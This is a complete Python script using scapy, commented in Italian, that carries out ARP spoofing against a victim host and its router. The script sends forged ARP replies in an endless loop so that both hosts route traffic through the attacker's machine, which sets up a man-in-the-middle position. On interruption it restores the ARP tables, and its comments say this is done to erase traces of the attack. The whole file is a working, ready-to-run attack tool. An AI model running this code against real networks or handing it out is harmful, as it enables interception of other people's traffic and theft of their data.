from scapy.all import *   # importa tutte le funzioni di scapy (Ether, ARP, sendp, getmacbyip, ...)
import sys                # serve per leggere gli argomenti da riga di comando (sys.argv)

# --- Funzione di ATTACCO ---
# Manda un pacchetto ARP falso al bersaglio (dest) per fargli credere
# che l'IP "src_ip" si trovi al NOSTRO MAC (quello dell'attaccante).
def arp_spoof(dest_ip, dest_mac, src_ip):
    # Ether(dst=dest_mac) -> incapsuliamo l'ARP in un frame Ethernet consegnato
    #   DIRETTAMENTE al MAC della vittima (livello 2): niente broadcast, niente warning.
    # op=2 -> risposta ARP ("is-at"); psrc=src_ip -> l'IP che impersoniamo;
    # pdst/hwdst -> a chi inviamo il pacchetto. NON impostiamo hwsrc, così
    #   scapy ci mette il nostro MAC reale: è proprio la bugia che vogliamo.
    packet = Ether(dst=dest_mac) / ARP(op=2, psrc=src_ip, pdst=dest_ip, hwdst=dest_mac)
    sendp(packet, verbose=False)   # sendp = invio a livello 2 (il pacchetto ha già Ether)

# --- Funzione di RIPRISTINO ---
# Manda un pacchetto ARP con i dati VERI, per rimettere a posto la tabella
# del bersaglio e cancellare le tracce dell'attacco.
def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
    # anche qui incapsuliamo in Ether verso il MAC reale del destinatario.
    # hwsrc=source_mac (il MAC REALE): diciamo la verità,
    #   cioè "source_ip sta al suo vero MAC".
    packet = Ether(dst=dest_mac) / ARP(op="is-at", hwsrc=source_mac, psrc=source_ip, hwdst=dest_mac, pdst=dest_ip)
    sendp(packet, verbose=False)

def Main():
    # leggiamo gli IP passati da riga di comando: argv[1]=vittima, argv[2]=router
    victim_ip = sys.argv[1]
    router_ip = sys.argv[2]
    # ricaviamo i MAC reali corrispondenti a quegli IP (scapy manda una richiesta ARP)
    victim_mac = getmacbyip(victim_ip)
    router_mac = getmacbyip(router_ip)
    try:
        print(" Sending spoofed ARP packet")
        # ciclo infinito: continuiamo ad avvelenare entrambi finché non interrompiamo
        while True:
            # diciamo alla VITTIMA che il router sta al nostro MAC
            arp_spoof(victim_ip, victim_mac, router_ip)
            # diciamo al ROUTER che la vittima sta al nostro MAC
            arp_spoof(router_ip, router_mac, victim_ip)
    # quando premiamo Ctrl+C l'esecuzione salta qui
    except KeyboardInterrupt:
        print(" Restoring ARP tables")
        # ripristiniamo le due tabelle con i MAC originali
        arp_restore(router_ip, router_mac, victim_ip, victim_mac)
        arp_restore(victim_ip, victim_mac, router_ip, router_mac)
        quit()   # chiude il programma

Main()   # avvia il programma
